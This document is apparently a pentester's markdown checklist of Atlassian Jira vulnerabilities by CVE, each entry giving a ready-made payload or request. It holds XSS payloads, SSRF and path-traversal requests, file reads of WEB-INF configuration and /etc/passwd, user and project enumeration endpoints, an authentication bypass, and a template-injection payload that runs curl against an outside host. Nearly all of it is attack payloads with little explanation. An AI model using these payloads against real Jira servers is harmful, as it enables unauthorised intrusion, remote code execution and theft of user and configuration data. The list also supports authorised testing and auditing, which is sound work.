## Combined Checklist

- [x] CVE-2017-9506 (SSRF)
```
Navigate to <JIRA_URL>/plugins/servlet/oauth/users/icon-uri?consumerUri=http://bing(.)com
```
- [ ] CVE-2018-5230 (XSS)
```
http://<JIRA>/pages/%3CIFRAME%20SRC%3D%22javascript%3Aalert%28%27XSS%27%29%22%3E.vm
```
- [x] CVE-2018-20824 (XSS)
```
Navigate to <JIRA_URL>/plugins/servlet/Wallboard/?dashboardId=10000&dashboardId=10000&cyclePeriod=alert(document.domain)
```
- [ ] CVE-2019-3396 (Path Traversal) [CG] this is confluence bug
```
POST /rest/tinymce/1/macro/preview HTTP/1.1
Host: JIRA
...

{"contentId":"1","macro":{"name":"widget","params":{"url":"https://www.viddler(.)com/v/23464dc5","width":"1000","height":"1000","_template":"file:///etc/passwd"},"body":""}}
```
- [x] CVE-2019-3402 (XSS) (you have to manually run this one due to false positives)
```
Navigate to <JIRA_URL>/secure/ConfigurePortalPages!default.jspa?view=search&searchOwnerUserName=%3Cscript%3Ealert(1)%3C/script%3E&Search=Search
```
- [x] CVE-2019-3403 (User Enumeration)
```
Navigate to <Jira_URL>/rest/api/2/user/picker?query=<user_name_here> 
```
- [x] CVE-2019-8442 (Sensitive Information Disclosure)
```
Navigate to <JIRA_URL>/s/thiscanbeanythingyouwant/_/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.xml
```
- [x] CVE-2019-8449 (User Information Disclosure)
```
Navigate to <JIRA_URL>/rest/api/latest/groupuserpicker?query=1&maxResults=50000&showAvatar=true
```
- [x] CVE-2019-8451 (SSRF)
```
Navigate to <JIRA_URL>/plugins/servlet/gadgets/makeRequest?url=https://<host_name>:1337@example.com
```
- [x] CVE-2019-11581 (SSTI)
```
a. Navigate to <JIRA_URL>/secure/ContactAdministrators!default.jspa
b. Try SSTI payload in subject and/or body:
$i18n.getClass().forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec('curl http://xyz.burp(.)net').waitFor()
```
- [x] CVE-2020-14178 (Project Key Enumeration)
```
a. Navigate to <JIRA_URL>/browse.<project_key>
b. Observe the error message on valid vs. invalid project key. Apart from the Enumeration, you can often get unauthenticated access to the project if the protections are not in place.
```
- [x] CVE-2020-14179 (Sensitive Information Disclosure)
```
Navigate to <JIRA_URL>/secure/QueryComponent!Default.jspa
```
- [x] CVE-2020-14181 (User Enumeration)
```
Navigate to <JIRA_URL>/secure/ViewUserHover.jspa?username=<uname>
```
- [x] CVE-2020-29453 - Pre-Auth Limited Arbitrary File Read
```
https://<JIRA>/s/1xqVb9EKKmXG4pzui1gHeg0yrna/_/%2e/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.xml
```
- [ ] CVE-2020-36287 [Atlassian JIRA: Incorrect Authorization]
```
Link: https://site.com/secure/Dashboard.jspa
POC: https://site.com/rest/dashboards/1.0/10000/gadget/%7BID%7D/prefs
```
- [x] CVE-2020-36289 (Username Enumeration)
```
Navigate to <JIRA_URL>/secure/QueryComponentRendererValue!Default.jspa?assignee=user:admin
```
- [x] CVE-2021-26086 (Atlassian Jira Server/Data Center 8.4.0 - Limited Remote File Read/Include)
```
PoC:
https://github.com/ColdFusionX/CVE-2021-26086
/_/;/WEB-INF/web.xml
/_/;/WEB-INF/decorators.xml
/_/;/WEB-INF/classes/seraph-config.xml
/_/;/META-INF/maven/com.atlassian.jira/jira-webapp-dist/pom.properties
/_/;/META-INF/maven/com.atlassian.jira/jira-webapp-dist/pom.xml
/_/;/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.xml
/_/;/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.properties
/_/%3B/WEB-INF/web.xml
/_/%3B/WEB-INF/decorators.xml
/_/%3B/WEB-INF/classes/seraph-config.xml
/_/%3B/META-INF/maven/com.atlassian.jira/jira-webapp-dist/pom.properties
/_/%3B/META-INF/maven/com.atlassian.jira/jira-webapp-dist/pom.xml
/_/%3B/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.xml
/_/%3B/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.properties
```
- [x] CVE-2022-0540 - Atlassian Jira Authentication Bypass
```
https://github.com/Pear1y/CVE-2022-0540-RCE
POC: http://IP:PORT/secure/WBSGanttManageScheduleJobAction.jspa;

```

- [ ] CVE-2022-26135 ( Full-Read Server Side Request Forgery in Mobile Plugin for Jira Data Center and Server )
```
https://github.com/assetnote/jira-mobile-ssrf-exploit

The following HTTP request can be used to reproduce this issue, once authenticated to the Jira instance:

POST /rest/nativemobile/1.0/batch HTTP/2
Host: issues.example.com
Cookie: JSESSIONID=44C6A24A15A1128CE78586A0FA1B1662; seraph.rememberme.cookie=818752%3Acc12c66e2f048b9d50eff8548800262587b3e9b1; atlassian.xsrf.token=AES2-GIY1-7JLS-HNZJ_db57d0893ec4d2e2f81c51c1a8984bde993b7445_lin
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Safari/537.36
Content-Type: application/json
Accept: application/json, text/javascript, */*; q=0.01
X-Requested-With: XMLHttpRequest
Origin: https://issues.example.com
Referer: https://issues.example.com/plugins/servlet/desk
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Content-Length: 63

{"requests":[{"method":"GET","location":"@example.com"}]}

```
- [x]  Service Desk Signup Available
```
https://<JIRA>/servicedesk/customer/user/signup
```
- [x] jira-unauth-popular-filters
```
https://<JIRA>/secure/ManageFilters.jspa?filterView=popular
```
- [x] jira-unauthenticated-dashboards
```
https://<JIRA>/rest/api/2/dashboard?maxResults=100
```
- [x] Unauth Resolution
```
https://<JIRA>/rest/api/2/resolution
```
- [x] Admin Project Dashboard Accessible
```
https://<JIRA>/rest/menu/latest/admin

```
- [x] Unauth Project Group
```
https://<JIRA>/rest/api/2/projectCategory?maxResults=100
```
- [ ] Unauth Query Component Field
```
/secure/QueryComponents!Jql.jspa?jql=
https://<JIRA>/secure/QueryComponent!Jql.jspa?jql=

ref: https://jira.atlassian.com/browse/JRASERVER-72003
```
- [x] Unauthenticated Popular Dashboard
```
https://<JIRA>/secure/ConfigurePortalPages!default.jspa?view=popular
```
- [x] CVE-2019-3401 | Unauthenticated Popular Filters 
```
https://<JIRA>/secure/ManageFilters.jspa?filterView=search&Search=Search&filterView=search&sortColumn=favcount&sortAscending=false
```
- [ ] Check Privileges Inside a Jira instance any user (even non-authenticated) can check its privileges in
```
/rest/api/2/mypermissions or 
/rest/api/3/mypermissions  
These endpoints will return your current privileges.If a non-authenticated user have any privilege, this is a vulnerability (bounty?).If an authenticated user have any unexpected privilege, this a a vuln.

#Check non-authenticated privileges
curl https://jira.some.example.com/rest/api/2/mypermissions | jq | grep -iB6 '"havePermission": true'
```
- [ ] a
- [ ] a
- [ ] a






Refs:
- [https://github.com/UGF0aWVudF9aZXJv/Atlassian-Jira-pentesting](https://github.com/UGF0aWVudF9aZXJv/Atlassian-Jira-pentesting)
- [https://github.com/Az0x7/vulnerability-Checklist/blob/main/Jire%20Vulnerability/jire.md](https://github.com/Az0x7/vulnerability-Checklist/blob/main/Jire%20Vulnerability/jire.md)
- [https://github.com/six2dez/pentest-book/blob/master/enumeration/webservices/jira.md](https://github.com/six2dez/pentest-book/blob/master/enumeration/webservices/jira.md)
- [https://github.com/sushantdhopat/JIRA_testing](https://github.com/sushantdhopat/JIRA_testing)
- [https://github.com/Faizee-Asad/JIRA-Vulnerabilities](https://github.com/Faizee-Asad/JIRA-Vulnerabilities)